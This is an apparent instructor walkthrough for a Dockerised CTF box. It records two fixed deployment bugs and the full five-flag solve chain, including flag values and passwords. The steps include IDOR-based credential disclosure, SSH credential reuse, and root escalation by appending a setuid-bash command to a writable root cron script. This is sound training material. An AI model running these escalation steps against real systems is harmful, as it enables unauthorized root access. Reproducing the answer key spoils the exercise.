# The Forgotten Administrator — live-platform walkthrough

This covers the **Docker build under `docker/`** — the one `ctf-orchestrator`
actually provisions per-team when this game goes live. It is a separate,
later containerization of the original standalone VM project (see
`forgotten-administrator-ctf`'s own `instructor-material/` for that
project's own walkthrough, which describes the VM, not this container).
Every command below was run for real against a freshly built image with
`CTF_SECRET=test-secret-12345`, confirming every one of the 5 genuine
flags end to end. Flag values here are specific to that test secret — a
real team gets different values via its own `team_secret`, same HMAC
scheme, same commands.

## Found and fixed while verifying (2026-12-17)

Two real bugs were live in this box before today, confirmed by
provisioning it and playing it exactly as a team would. (Flag 1/OSINT
was suspected missing at first, based on a stale `/materials/osint/...`
path in the old instructor walkthrough -- that was a wrong lead: Flag 1
has always worked correctly via the real `/project` and `/profile`
routes, confirmed live. No change was needed or made there.)

1. **The decrypt tool lived at `/opt/shared/flagcrypto.py`, but every
   piece of documentation (instructor walkthrough, privesc design doc,
   even the original VM's own `deploy-flags.sh`) says `/opt/tools/`.**
   A player SSH'd in as `admin` following those docs got "No such file
   or directory" at Flag 4 and couldn't go further. Renamed the live
   path to `/opt/tools` throughout `Dockerfile`, `app.py`, and
   `boot_setup.py` to match, rather than rewrite every doc.
2. **`python3 /opt/tools/flagcrypto.py` crashed with `ModuleNotFoundError:
   No module named 'cryptography'`** when run with the system Python (as
   every doc's command literally does) — `cryptography` was only
   installed inside the build-time `/opt/venv`, never for the system
   interpreter a player's SSH session actually uses. Fixed by adding
   `python3-cryptography` to the Dockerfile's apt install line.

The existing `tests/test_phase9_forgotten_administrator.py` in this repo
also hardcoded the stale `/opt/venv/bin/python3 /opt/shared/flagcrypto.py`
invocation and would have masked exactly this bug (it never ran as a
real player would) -- fixed to call plain `python3 /opt/tools/flagcrypto.py`
instead, matching the documented player experience.

## Full verified chain

```
docker build -t ctf-boxes/bonus-forgotten-administrator:latest -f docker/Dockerfile .
docker run -d -p 5000:5000 -p 2222:22 -e CTF_SECRET=<team_secret> ctf-boxes/bonus-forgotten-administrator:latest
```

**Flag 1 — OSINT** (unauth):
```
curl http://<host>:5000/project
# -> changelog's v0.4 line: HLC{35be3b66ec}
curl http://<host>:5000/profile
# -> decoy: FFLAG{old_profile_rev1_55c2}
```

**Flag 2 — metadata** (unauth):
```
curl http://<host>:5000/materials/metadata/handover_photo.png -o photo.png
exiftool -Comment photo.png
# -> HLC{63d291a755}
```

**Flag 3 — git history + crypto** (unauth):
```
curl http://<host>:5000/materials/stage3/stage3-git-history.tar.gz -o s3.tar.gz
tar xzf s3.tar.gz && cd stage3-git-history
git log --oneline   # HEAD~1 is a louder decoy (password old-wifi-2018); go one further
git show HEAD~2:handover_backup.enc > backup.enc
curl http://<host>:5000/materials/tools/flagcrypto.py -o flagcrypto.py
python3 flagcrypto.py decrypt BlueHarbor-99 backup.enc -
# -> HLC{0c1a8ff03f}  -- keep this value, it's Flag 5's password later
```

**Flag 4 — web IDOR -> credential-reuse SSH foothold**:
```
# log in as john / Summer2019! at /login, then:
curl -b cookies.txt http://<host>:5000/records/2
# -> discloses admin's password: N3tOps-Diag#7 (same password on the box itself)

ssh admin@<host> -p 2222      # password: N3tOps-Diag#7
python3 /opt/tools/flagcrypto.py decrypt oldhandoff-rotate-2024 /home/admin/flags/original_flag_4.enc -
# -> HLC{96e18a71a0}
```

**Flag 5 — privilege escalation + root**:
```
# still as admin over SSH:
ls -la /etc/cron.d/admin-tools-cleanup      # root cron, runs /opt/admin-tools/cleanup.sh every minute
ls -la /opt/admin-tools/cleanup.sh          # root:admin, mode 664 -- admin's own primary group can write it
echo 'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash' >> /opt/admin-tools/cleanup.sh
sleep 60   # wait for the next cron tick
/tmp/rootbash -p -c 'id'
# -> euid=0(root)
/tmp/rootbash -p -c 'python3 /opt/tools/flagcrypto.py decrypt "HLC{0c1a8ff03f}" /root/final_evidence.enc -'
# -> HLC{dc0e90f1de}   (password is Flag 3's *decrypted value*, not BlueHarbor-99)
```

All 5 values above were independently cross-checked against
`generate_flags.flag_for(CTF_SECRET, n)` computed directly — they match
exactly, confirming the box's own flags and the platform's
`ctf-platform/app/flags.py:expected_flag()` derive the identical value
for the same team/box/flag-number, so a live submission on the real
platform will accept these.
